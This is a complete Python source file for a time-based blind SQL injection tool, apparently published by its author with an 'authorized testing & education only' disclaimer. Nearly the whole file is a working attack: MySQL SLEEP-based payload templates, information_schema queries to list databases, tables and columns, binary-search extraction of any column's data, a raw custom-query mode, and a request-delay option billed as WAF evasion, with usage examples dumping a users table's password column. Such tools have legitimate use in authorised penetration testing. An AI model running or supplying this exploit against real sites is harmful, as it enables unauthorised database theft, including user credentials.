#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║        Time-Based Blind SQL Injection Toolkit v1.0           ║
║                      time-blind-sqli                         ║
╚══════════════════════════════════════════════════════════════╝

Developed by Toxpox (github.com/Toxpox)

This tool is built strictly for educational purposes and
authorized penetration testing. Please don't be that guy
who uses it on systems without permission — it's illegal
and you'll ruin it for everyone.
"""

import requests
import sys
import time
import argparse
import json
import os
import re
import logging
from datetime import datetime
from dataclasses import dataclass
from typing import Optional

# rich makes terminal output look sick — if it's not installed I just fall back to print
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table
    from rich.progress import (
        Progress, SpinnerColumn, BarColumn, TextColumn,
        TimeElapsedColumn, TaskProgressColumn
    )
    from rich.text import Text
    from rich.rule import Rule
    from rich.traceback import install as install_rich_traceback
    from rich.logging import RichHandler
    from rich.markup import escape

    install_rich_traceback(show_locals=False)
    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False

console = Console() if RICH_AVAILABLE else None

# logging — rich handler when available, plain format when not
if RICH_AVAILABLE:
    logging.basicConfig(
        level=logging.WARNING,
        format="%(message)s",
        handlers=[RichHandler(console=console, show_path=False, markup=True)],
    )
else:
    logging.basicConfig(
        level=logging.WARNING,
        format="[%(levelname)s] %(message)s",
    )

logger = logging.getLogger("time_blind_sqli")


# custom exceptions so I'm not spamming sys.exit() all over the place
class LengthNotFoundError(Exception):
    """length detection failed — probably WAF or wrong endpoint"""
    pass


class ExtractionError(Exception):
    """something broke during char-by-char extraction"""
    pass


# threw everything into a dataclass so I don't have to drag 15 args around
@dataclass
class Config:
    url: str
    method: str = "POST"
    param: str = "search"
    sleep_time: int = 5
    cookie: Optional[str] = None
    extra_headers: Optional[list] = None
    delay: float = 0.0
    timeout: int = 10
    no_verify: bool = False
    extract: str = "database"
    table: Optional[str] = None
    column: Optional[str] = None
    query: Optional[str] = None
    output: Optional[str] = None
    max_retries: int = 3
    verbose: bool = False

    @classmethod
    def from_args(cls, args: argparse.Namespace) -> "Config":
        return cls(
            url=args.url,
            method=args.method.upper(),
            param=args.param,
            sleep_time=args.sleep,
            cookie=args.cookie,
            extra_headers=args.header,
            delay=args.delay,
            timeout=args.timeout,
            no_verify=args.no_verify,
            extract=args.extract,
            table=args.table,
            column=args.column,
            query=args.query,
            output=args.output,
            max_retries=args.retries,
            verbose=args.verbose,
        )


# my payload templates — IF(condition, SLEEP(n), 0) is the core trick here
PAYLOADS = {
    "length_eq": "' OR IF(LENGTH(({query}))={length}, SLEEP({sleep}), 0) -- -",
    "length_lt": "' OR IF(LENGTH(({query}))<{length}, SLEEP({sleep}), 0) -- -",
    "char_eq": "' OR IF(ASCII(SUBSTRING(({query}),{pos},1))={char}, SLEEP({sleep}), 0) -- -",
    "char_lt": "' OR IF(ASCII(SUBSTRING(({query}),{pos},1))<{char}, SLEEP({sleep}), 0) -- -",
}

# SQL subqueries — boring information_schema stuff but it works everywhere
QUERIES = {
    "database": "SELECT DATABASE()",
    "user": "SELECT CURRENT_USER()",
    "version": "SELECT VERSION()",
    "tables": (
        "SELECT table_name FROM information_schema.tables "
        "WHERE table_schema=DATABASE() LIMIT 1 OFFSET {offset}"
    ),
    "columns": (
        "SELECT column_name FROM information_schema.columns "
        "WHERE table_name='{table}' LIMIT 1 OFFSET {offset}"
    ),
    "data": "SELECT {column} FROM {table} LIMIT 1 OFFSET {offset}",
}

# keeping count of requests + timing so the stats look cool at the end
stats = {"requests": 0, "start_time": None}


# ═══════════════════════════════════
# banner + ui — gotta look the part
# ═══════════════════════════════════


CYBER_BANNER = """
    +-------------------------------------------------------------+
    |  .█▀▀.█▀█.█░░░░░█▀▀.█░█.▀█▀.█▀▄.█▀█.█▀▀.▀█▀.█▀█.█▀▄         |
    |  .▀▀█.█░█.█░░░░░█▀▀.▄▀▄.░█░.█▀▄.█▀█.█░░░░█░.█░█.█▀▄         |
    |  .▀▀▀.▀▀▀.▀▀▀░░░▀▀▀.▀░▀.░▀░.▀░▀.▀░▀.▀▀▀░░▀░.▀▀▀.▀░▀         |
    |                                                             |
    |     [*] Time-Based Blind SQL Injection Toolkit [*]          |
    |                        v1.0                                 |
    +-------------------------------------------------------------+
"""


def print_banner():
    if RICH_AVAILABLE:
        banner_text = Text(CYBER_BANNER, style="bold cyan")
        disclaimer = Text(
            "    ⚠  FOR AUTHORIZED TESTING & EDUCATION ONLY  ⚠",
            style="bold red"
        )
        console.print(banner_text)
        console.print(disclaimer)
        console.print(
            Rule(
                title="[bold bright_green]>> INITIALIZING TIME-BASED VECTOR <<[/]",
                style="bright_green",
            )
        )
    else:
        print(CYBER_BANNER)
        print("    [!] FOR AUTHORIZED TESTING & EDUCATION ONLY [!]\n")


def print_config(config: Config):
    """just prints what I'm about to run so I can double check before it fires"""
    if RICH_AVAILABLE:
        table = Table(show_header=False, box=None, padding=(0, 2))
        table.add_column("Key", style="bright_cyan", width=16)
        table.add_column("Value", style="bright_white")

        table.add_row("🎯 Target", config.url)
        table.add_row("📡 Method", config.method)
        table.add_row("💉 Parameter", config.param)
        table.add_row("⏳ Sleep Time", f"{config.sleep_time} seconds")
        table.add_row("🔍 Extract", config.extract)
        table.add_row("🔁 Retries", str(config.max_retries))
        if config.delay:
            table.add_row("⏱️  Req Delay", f"{config.delay}s (WAF evasion)")
        if config.cookie:
            table.add_row("🍪 Cookie", config.cookie[:40] + "..." if len(config.cookie) > 40 else config.cookie)

        console.print(Panel(
            table,
            title="[bold bright_green]⚙ ATTACK CONFIGURATION[/]",
            border_style="bright_green",
            padding=(1, 2),
        ))
    else:
        print(f"[i] Target      : {config.url}")
        print(f"[i] Method      : {config.method}")
        print(f"[i] Parameter   : {config.param}")
        print(f"[i] Sleep Time  : {config.sleep_time}s")
        print(f"[i] Extract     : {config.extract}")


# ═══════════════════════════════════
# http layer — session + request logic
# ═══════════════════════════════════

def build_session(config: Config) -> requests.Session:
    """reusing connections is way faster than opening fresh ones every time"""
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
    })

    if config.cookie:
        session.headers["Cookie"] = config.cookie

    if config.extra_headers:
        for h in config.extra_headers:
            key, _, val = h.partition(":")
            session.headers[key.strip()] = val.strip()

    if config.no_verify:
        session.verify = False
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    return session


def send_request(
    session: requests.Session, url: str, payload: str, config: Config
) -> tuple:
    """
    fire the request and clock how long it takes.
    the trick: if it times out but we waited >= sleep_time, that's actually a HIT.
    the SLEEP() did its thing, timeout just cut it short.
    """
    # timeout needs breathing room above sleep_time, otherwise legit sleeps get cut off
    req_timeout = max(config.timeout, config.sleep_time + 5)

    for attempt in range(config.max_retries):
        t0 = time.time()
        try:
            if config.method == "GET":
                res = session.get(
                    url,
                    params={config.param: payload},
                    timeout=req_timeout,
                )
            else:
                res = session.post(
                    url,
                    data={config.param: payload},
                    timeout=req_timeout,
                )

            stats["requests"] += 1
            elapsed = time.time() - t0
            return res, elapsed

        except requests.exceptions.ReadTimeout:
            stats["requests"] += 1
            elapsed = time.time() - t0
            # timed out but the delay matches sleep? that's a hit, not an error
            if elapsed >= config.sleep_time * 0.85:
                return None, elapsed

            # nah this one's a real timeout, retry it
            wait = 2 ** attempt
            logger.warning(
                f"Unexpected timeout ({elapsed:.1f}s, attempt {attempt + 1}/{config.max_retries}). "
                f"Retrying in {wait}s..."
            )
            if attempt == config.max_retries - 1:
                _fatal(f"[!] Request timed out unexpectedly after {config.max_retries} attempts.")
            time.sleep(wait)

        except requests.exceptions.ConnectionError:
            wait = 2 ** attempt
            logger.warning(
                f"Connection refused (attempt {attempt + 1}/{config.max_retries}). "
                f"Retrying in {wait}s..."
            )
            if attempt == config.max_retries - 1:
                _fatal("[!] Connection refused after max retries. Target down?")
            time.sleep(wait)

        except requests.exceptions.RequestException as e:
            _fatal(f"[!] Request error: {e}")

    # shouldn't reach here but who knows
    _fatal("[!] Unexpected error in send_request loop.")


def is_sleeping(
    session: requests.Session, url: str, payload: str, config: Config
) -> bool:
    """
    did the server actually sleep? I check if the response took roughly as long as
    my SLEEP value. using 85% threshold bc network jitter is a thing —
    with sleep=5, anything over ~4.25s I count as true.
    """
    if config.delay:
        time.sleep(config.delay)

    _, elapsed = send_request(session, url, payload, config)
    threshold = config.sleep_time * 0.85
    result = elapsed >= threshold
    logger.debug(f"is_sleeping → {elapsed:.3f}s vs {threshold:.3f}s → {result}")
    return result


# ═══════════════════════════════════
# extraction engine — where the magic happens
# ═══════════════════════════════════

def get_string_length(
    session: requests.Session, url: str, query: str, config: Config
) -> int:
    """
    gotta know the length before I can extract chars.
    I check 16, 32, 64... to find a ceiling, then binary search the exact value.
    way fewer requests than brute forcing from 1 to 512.
    """
    if RICH_AVAILABLE:
        console.print(
            f"  [bright_cyan]🔎 Detecting length:[/] [dim]{escape(query)}[/]"
        )
    else:
        print(f"\n[*] Detecting length of: {query}")

    # find a rough upper bound first — no point binary searching 1–512 every time
    high = 0
    for max_len in [16, 32, 64, 128, 256, 512]:
        payload = PAYLOADS["length_lt"].format(query=query, length=max_len+1, sleep=config.sleep_time)
        if is_sleeping(session, url, payload, config):
            high = max_len
            break
    else:
        high = 512  # whatever, it's huge, just cap it

    low = 1
    while low <= high:
        mid = (low + high) // 2

        if RICH_AVAILABLE:
            console.print(
                f"\r  [yellow]  ⟫ testing length ≈ {mid}[/]  ",
                end="",
            )
        else:
            sys.stdout.write(f"\r[~] Testing length = {mid}  ")
            sys.stdout.flush()

        payload_eq = PAYLOADS["length_eq"].format(query=query, length=mid, sleep=config.sleep_time)
        if is_sleeping(session, url, payload_eq, config):
            if RICH_AVAILABLE:
                console.print(
                    f"\r  [bold bright_green]  ✓ Length = {mid}[/]            "
                )
            else:
                print(f"\n[+] Length = {mid}")
            return mid

        payload_lt = PAYLOADS["length_lt"].format(query=query, length=mid, sleep=config.sleep_time)
        if is_sleeping(session, url, payload_lt, config):
            high = mid - 1
        else:
            low = mid + 1

    raise LengthNotFoundError(
        f"Could not determine length for query: {query}"
    )


def extract_string(
    session: requests.Session,
    url: str,
    query: str,
    length: int,
    config: Config,
    label: str = "value",
) -> str:
    """
    the meat of it — binary search each character's ASCII value.
    ~7 requests per char instead of ~95 brute force. list + join at the end.
    """
    chars = []

    if RICH_AVAILABLE:
        with Progress(
            SpinnerColumn("dots12", style="bright_green"),
            TextColumn("[bright_cyan]{task.description}[/]"),
            BarColumn(bar_width=30, style="bright_black", complete_style="bright_green", finished_style="bold green"),
            TaskProgressColumn(),
            # no hardcoded color here — I set the colors dynamically per character below
            TextColumn("{task.fields[current]}"),
            TimeElapsedColumn(),
            console=console,
            transient=True,
        ) as progress:
            task = progress.add_task(
                f"Extracting {label}", total=length, current=""
            )

            for pos in range(1, length + 1):
                low, high = 32, 126  # printable ASCII only, anything else = '?'

                while low <= high:
                    mid = (low + high) // 2
                    
                    # hacker decode vibes: green = found, red = current guess, grey cursor
                    known_str = escape("".join(chars))
                    guess_char = escape(chr(mid))
                    styled_text = f"[bold bright_green]{known_str}[/][bold bright_red]{guess_char}[/][dim]▒[/]"
                    
                    progress.update(
                        task, current=styled_text
                    )

                    payload_eq = PAYLOADS["char_eq"].format(query=query, pos=pos, char=mid, sleep=config.sleep_time)
                    
                    if is_sleeping(session, url, payload_eq, config):
                        chars.append(chr(mid))
                        progress.update(task, advance=1)
                        break

                    payload_lt = PAYLOADS["char_lt"].format(query=query, pos=pos, char=mid, sleep=config.sleep_time)
                    if is_sleeping(session, url, payload_lt, config):
                        high = mid - 1
                    else:
                        low = mid + 1
                else:
                    chars.append("?")
                    progress.update(task, advance=1)

        result = "".join(chars)
        console.print(
            f"  [bold bright_green]  ✓ Extracted:[/] [bold white]{escape(result)}[/]"
        )
    else:
        for pos in range(1, length + 1):
            low, high = 32, 126

            while low <= high:
                mid = (low + high) // 2
                sys.stdout.write(
                    f"\r[>] [{pos}/{length}] {''.join(chars)}{chr(mid)}   "
                )
                sys.stdout.flush()

                payload_eq = PAYLOADS["char_eq"].format(query=query, pos=pos, char=mid, sleep=config.sleep_time)
                if is_sleeping(session, url, payload_eq, config):
                    chars.append(chr(mid))
                    break

                payload_lt = PAYLOADS["char_lt"].format(query=query, pos=pos, char=mid, sleep=config.sleep_time)
                if is_sleeping(session, url, payload_lt, config):
                    high = mid - 1
                else:
                    low = mid + 1
            else:
                chars.append("?")

        result = "".join(chars)
        print(f"\n[+] Extracted: {result}")

    return result


def extract_list(
    session: requests.Session,
    url: str,
    query_template: str,
    config: Config,
    fmt_kwargs: Optional[dict] = None,  # don't use {} here, mutable default trap
) -> list:
    """
    just loops OFFSET 0, 1, 2... until the query stops returning anything.
    I use this for tables, columns, data rows — anything with multiple results.
    """
    if fmt_kwargs is None:
        fmt_kwargs = {}

    items = []
    offset = 0

    while True:
        query = query_template.format(offset=offset, **fmt_kwargs)

        try:
            length = get_string_length(session, url, query, config)
        except LengthNotFoundError:
            break  # nothing left

        value = extract_string(
            session, url, query, length, config, label=f"row[{offset}]"
        )
        if not value or value.strip() == "?":
            break

        items.append(value)

        if RICH_AVAILABLE:
            console.print(
                f"  [bright_green]  📦 [{offset}][/] [bold]{escape(value)}[/]"
            )
        else:
            print(f"    [{offset}] {value}")

        offset += 1

    return items


# ═══════════════════════════════════
# input validation — don't inject yourself lol
# ═══════════════════════════════════

_SAFE_IDENTIFIER = re.compile(r"^[a-zA-Z0-9_]+$")


def validate_identifier(value: str, name: str):
    """only alphanumeric + underscore — don't want my own tool to inject itself"""
    if not _SAFE_IDENTIFIER.match(value):
        _fatal(
            f"[!] Invalid {name}: '{value}'. "
            f"Only alphanumeric characters and underscores are allowed."
        )


# ═══════════════════════════════════
# output — saving and printing results
# ═══════════════════════════════════

def save_results(data: dict, output_path: str):
    """dump to json — hardcoded utf-8 because windows was mangling my turkish chars"""
    os.makedirs(
        os.path.dirname(output_path) if os.path.dirname(output_path) else ".",
        exist_ok=True,
    )
    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2, ensure_ascii=False)

    if RICH_AVAILABLE:
        console.print(
            f"\n  [bold bright_green]💾 Results saved → [underline]{output_path}[/][/]"
        )
    else:
        print(f"\n[+] Results saved → {output_path}")


def print_results(data: dict):
    """final summary — shows everything I pulled out in a nice table"""
    elapsed = time.time() - stats["start_time"] if stats["start_time"] else 0

    if RICH_AVAILABLE:
        console.print()
        console.print(
            Rule(title="[bold bright_green]✅ EXTRACTION COMPLETE[/]", style="bright_green")
        )

        # how long it took + how many requests — helps me gauge target speed
        stats_table = Table(show_header=False, box=None, padding=(0, 3))
        stats_table.add_column(style="bright_cyan")
        stats_table.add_column(style="bright_white")
        stats_table.add_row("⏱️  Elapsed", f"{elapsed:.1f}s")
        stats_table.add_row("📡 Requests", str(stats["requests"]))
        stats_table.add_row(
            "🕐 Timestamp", datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        )
        console.print(
            Panel(stats_table, border_style="bright_black", title="[dim]Statistics[/]")
        )

        # the actual loot
        result_table = Table(
            title="[bold bright_green]🗃️  EXTRACTED DATA[/]",
            show_lines=True,
            border_style="bright_green",
            header_style="bold bright_cyan",
            title_style="bold",
        )
        result_table.add_column("Key", style="bright_cyan", width=20)
        result_table.add_column("Value", style="bright_white")

        for key, val in data.items():
            if isinstance(val, list):
                formatted = "\n".join(
                    f"[bright_yellow][{i}][/] {escape(item)}"
                    for i, item in enumerate(val)
                )
                result_table.add_row(key, formatted)
            else:
                result_table.add_row(key, escape(str(val)))

        console.print(result_table)
        console.print()
    else:
        print(f"\n{'=' * 56}")
        print(f"  EXTRACTION COMPLETE  -  {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"  Requests: {stats['requests']}  |  Elapsed: {elapsed:.1f}s")
        print(f"{'=' * 56}")
        for key, val in data.items():
            if isinstance(val, list):
                print(f"  {key}:")
                for i, item in enumerate(val):
                    print(f"      [{i}] {item}")
            else:
                print(f"  {key}: {val}")
        print(f"{'=' * 56}\n")


# ═══════════════════════════════════
# helpers — small stuff
# ═══════════════════════════════════

def _fatal(message: str):
    """print error and bail. not graceful but gets the job done"""
    if RICH_AVAILABLE:
        console.print(f"\n  [bold red]{message}[/]\n")
    else:
        print(f"\n{message}\n")
    sys.exit(1)


# ═══════════════════════════════════
# cli args — kept it similar to blind_sqli
# ═══════════════════════════════════

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="time_blind_sqli_extractor",
        description=(
            "[*] Time-Based Blind SQL Injection Toolkit v1.0\n"
            "    Developed by Toxpox — Educational Use Only"
        ),
        formatter_class=argparse.RawTextHelpFormatter,
        epilog=(
            "Examples:\n"
            '  %(prog)s -u http://target/search -p email --sleep 5\n'
            '  %(prog)s -u http://target/search --sleep 3 --extract tables\n'
            '  %(prog)s -u http://target/search --sleep 4 --extract data '
            "--table users --column password\n"
        ),
    )

    # target stuff
    target = p.add_argument_group("[>] Target")
    target.add_argument("-u", "--url", required=True, help="Target URL")
    target.add_argument(
        "-m", "--method", default="POST", choices=["GET", "POST"],
        help="HTTP method (default: POST)",
    )
    target.add_argument(
        "-p", "--param", default="search",
        help="Vulnerable parameter name (default: search)",
    )
    target.add_argument(
        "-s", "--sleep", type=int, default=5, dest="sleep",
        help=(
            "Seconds to sleep on TRUE condition (default: 5)\n"
            "Keep it above your natural latency!"
        ),
    )

    # auth — cookies, headers etc.
    auth = p.add_argument_group("[>] Auth & Headers")
    auth.add_argument(
        "-c", "--cookie",
        help="Cookie header value (e.g. 'session=abc123')",
    )
    auth.add_argument(
        "-H", "--header", action="append", metavar="Name: Value",
        help="Extra header (repeatable, e.g. -H 'X-Forwarded-For: 127.0.0.1')",
    )

    # extraction mode
    mode = p.add_argument_group("[>] Extraction Mode")
    mode.add_argument(
        "--extract", default="database",
        choices=["database", "user", "version", "tables", "columns", "data", "custom"],
        help="What to extract (default: database)",
    )
    mode.add_argument(
        "--table", help="Table name (required for --extract columns/data)"
    )
    mode.add_argument(
        "--column", help="Column name (required for --extract data)"
    )
    mode.add_argument(
        "--query",
        help='Raw SQL sub-query for --extract custom\ne.g. "SELECT secret FROM users LIMIT 1"',
    )

    # tuning knobs
    tuning = p.add_argument_group("[>] Tuning")
    tuning.add_argument(
        "--delay", type=float, default=0,
        help="Seconds between requests (WAF evasion, default: 0)",
    )
    tuning.add_argument(
        "--timeout", type=int, default=10,
        help="Base request timeout in seconds (default: 10)",
    )
    tuning.add_argument(
        "--retries", type=int, default=3,
        help="Max retries on connection failure (default: 3)",
    )
    tuning.add_argument(
        "--no-verify", action="store_true",
        help="Disable TLS certificate verification",
    )

    # output
    out = p.add_argument_group("[>] Output")
    out.add_argument(
        "-o", "--output",
        help="Save results to JSON file (e.g. results.json)",
    )
    out.add_argument(
        "-v", "--verbose", action="store_true",
        help="Enable verbose/debug logging",
    )

    return p


# ═══════════════════════════════════
# main — everything comes together here
# ═══════════════════════════════════

def main():
    parser = build_parser()
    args = parser.parse_args()
    config = Config.from_args(args)

    # -v = dump every single request to terminal
    if config.verbose:
        logger.setLevel(logging.DEBUG)

    # show what we're about to do
    print_banner()
    print_config(config)

    # fire up the session
    session = build_session(config)

    # clock starts now
    stats["start_time"] = time.time()
    stats["requests"] = 0

    results = {
        "target": config.url,
        "timestamp": datetime.now().isoformat(),
        "extracted": {},
    }

    # pick the right extraction path based on --extract flag
    mode = config.extract

    try:
        if mode in ("database", "user", "version"):
            query = QUERIES[mode]
            length = get_string_length(session, config.url, query, config)
            value = extract_string(
                session, config.url, query, length, config, label=mode
            )
            results["extracted"][mode] = value

        elif mode == "tables":
            tables = extract_list(session, config.url, QUERIES["tables"], config)
            results["extracted"]["tables"] = tables

        elif mode == "columns":
            if not config.table:
                parser.error("--extract columns requires --table <name>")
            validate_identifier(config.table, "table name")
            cols = extract_list(
                session,
                config.url,
                QUERIES["columns"],
                config,
                fmt_kwargs={"table": config.table},
            )
            results["extracted"]["columns"] = cols

        elif mode == "data":
            if not config.table or not config.column:
                parser.error("--extract data requires both --table and --column")
            validate_identifier(config.table, "table name")
            validate_identifier(config.column, "column name")

            # template the query but leave {offset} for extract_list to fill in
            query_tmpl = (
                f"SELECT {config.column} FROM {config.table} "
                "LIMIT 1 OFFSET {offset}"
            )
            rows = extract_list(session, config.url, query_tmpl, config)
            results["extracted"]["data"] = rows

        elif mode == "custom":
            if not config.query:
                parser.error("--extract custom requires --query '<SQL>'")
            query = config.query
            length = get_string_length(session, config.url, query, config)
            value = extract_string(
                session, config.url, query, length, config, label="custom"
            )
            results["extracted"]["custom"] = value

    except LengthNotFoundError as e:
        _fatal(f"[!] {e}")
    except ExtractionError as e:
        _fatal(f"[!] {e}")

    # finished — show what I got
    print_results(results["extracted"])

    if config.output:
        save_results(results, config.output)

    # done
    if RICH_AVAILABLE:
        console.print(
            Panel(
                "[bold bright_green]Session complete. Stay ethical. 🛡️[/]",
                border_style="bright_green",
            )
        )


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        if RICH_AVAILABLE:
            console.print(
                "\n\n  [bold red]⚠ Interrupted by user. Exiting cleanly.[/]\n"
            )
        else:
            print("\n\n[!] Interrupted by user. Exiting cleanly.\n")
        sys.exit(0)